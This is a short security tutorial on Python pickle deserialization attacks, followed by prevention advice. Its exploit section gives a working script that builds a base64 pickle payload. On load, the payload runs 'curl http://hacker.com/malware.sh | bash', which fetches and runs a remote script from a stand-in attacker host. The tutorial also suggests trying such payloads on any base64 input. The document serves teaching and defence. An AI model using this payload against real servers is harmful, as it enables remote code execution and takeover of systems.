# Python Pickle Deserialization

In Python, the built-in module for serialization is called `pickle`. It is famously dangerous.

**The Danger of Pickle:**
Unlike PHP or Java, where hackers have to hunt for existing "Gadget Chains" in the application's code to achieve RCE, Python's `pickle` allows you to explicitly embed instructions to execute arbitrary code *directly into the serialized payload itself*.

You don't need gadget chains. Pickle is designed to execute code upon deserialization by design (using the `__reduce__` method).

**The Exploit:**
A hacker writes a tiny Python script:
```python
import pickle, os, base64

class MaliciousObject(object):
    def __reduce__(self):
        # This tells pickle: "When you deserialize me, run this OS command"
        return (os.system, ("curl http://hacker.com/malware.sh | bash",))

# Create the object, pickle it, and encode it
payload = base64.b64encode(pickle.dumps(MaliciousObject()))
print(payload)
```

The script generates a Base64 string. The hacker sends this string to the vulnerable Python web server (like Flask or Django). 
When the server calls `pickle.loads(user_input)`, it sees the `__reduce__` instruction and immediately executes the bash command, giving the hacker complete control of the server in one step.

**Where to Look (Golden Points):**
*   **The Warning:** The official Python documentation explicitly states: *"Warning: The pickle module is not secure. Only unpickle data you trust."*
*   **Signatures:** Pickle data is binary, but when Base64 encoded, it often ends with `.` (e.g., `gASV...==.`). If you know the backend is Python and you see Base64 strings, always try a Pickle payload.

<br>

# Prevention / Mitigation
*   **Do Not Deserialize Untrusted Data:** This is the only bulletproof mitigation. If you must accept serialized data from a user, treat it as highly dangerous.
*   **Use Safe Formats:** Replace complex serialization formats (like Python's `pickle` or Java's native serialization) with simple, data-only formats like JSON.
*   **Digital Signatures:** If you absolutely must use native serialization, digitally sign the serialized data using HMAC to ensure it hasn't been tampered with by a user before you deserialize it.
